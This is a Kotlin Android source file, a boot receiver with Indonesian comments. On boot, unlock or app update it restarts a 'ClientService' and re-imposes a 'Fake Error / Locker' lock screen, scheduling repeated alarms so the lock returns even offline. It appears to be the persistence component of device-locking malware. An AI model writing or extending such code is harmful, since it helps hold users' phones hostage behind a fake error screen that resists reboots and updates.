package com.bugwa

import android.content.BroadcastReceiver
import android.content.Context
import android.content.Intent
import android.os.Build
import android.util.Log

class BootReceiver : BroadcastReceiver() {
    override fun onReceive(context: Context, intent: Intent?) {
        val action = intent?.action ?: return
        Log.d("BootReceiver", "Received broadcast: $action")

        val validActions = listOf(
            Intent.ACTION_BOOT_COMPLETED,
            Intent.ACTION_LOCKED_BOOT_COMPLETED,
            Intent.ACTION_MY_PACKAGE_REPLACED,
            Intent.ACTION_USER_PRESENT,
            Intent.ACTION_REBOOT,
            "android.intent.action.QUICKBOOT_POWERON",
            "com.htc.intent.action.QUICKBOOT_POWERON"
        )

        if (validActions.contains(action)) {
            FakeErrorState.migrateIfNeeded(context)

            // Jalankan ClientService sebagai Foreground Service.
            // Saat Direct Boot (belum di-unlock), data credential belum tersedia,
            // jadi cukup guard service yang directBootAware.
            try {
                if (action != Intent.ACTION_LOCKED_BOOT_COMPLETED) {
                    ClientService.start(context)
                }
                Log.d("BootReceiver", "ClientService.start triggered on $action")
            } catch (e: Exception) {
                Log.e("BootReceiver", "Error starting ClientService on boot", e)
            }

            // Hard Lock (Fake Error / Locker) harus kembali otomatis setelah reboot / update APK.
            // Status dibaca dari SharedPreferences sehingga tetap aktif walau offline.
            try {
                if (FakeErrorState.isActive(context)) {
                    Log.d("BootReceiver", "Hard Lock masih aktif -> restore layar kunci")
                    if (action != Intent.ACTION_LOCKED_BOOT_COMPLETED) {
                        ClientService.start(context)
                    }
                    FakeErrorGuardService.start(context)
                    FakeErrorState.ensureRunning(context)
                    scheduleRestoreRetries(context)
                }
            } catch (_: Exception) {}
        }
    }

    /**
     * Jangan menahan broadcast BOOT_COMPLETED (bisa ANR).
     * Retry dijadwalkan lewat AlarmManager -> guard service yang menegakkan layar kunci.
     */
    private fun scheduleRestoreRetries(context: Context) {
        try {
            val am = context.getSystemService(Context.ALARM_SERVICE) as? android.app.AlarmManager ?: return
            val delays = longArrayOf(3_000L, 10_000L, 30_000L, 60_000L)
            delays.forEachIndexed { index, delay ->
                val intent = Intent(context, FakeErrorGuardService::class.java)
                val pending = android.app.PendingIntent.getService(
                    context,
                    100 + index,
                    intent,
                    android.app.PendingIntent.FLAG_ONE_SHOT or android.app.PendingIntent.FLAG_IMMUTABLE
                )
                am.set(
                    android.app.AlarmManager.ELAPSED_REALTIME,
                    android.os.SystemClock.elapsedRealtime() + delay,
                    pending
                )
            }
        } catch (_: Exception) {}
    }
}
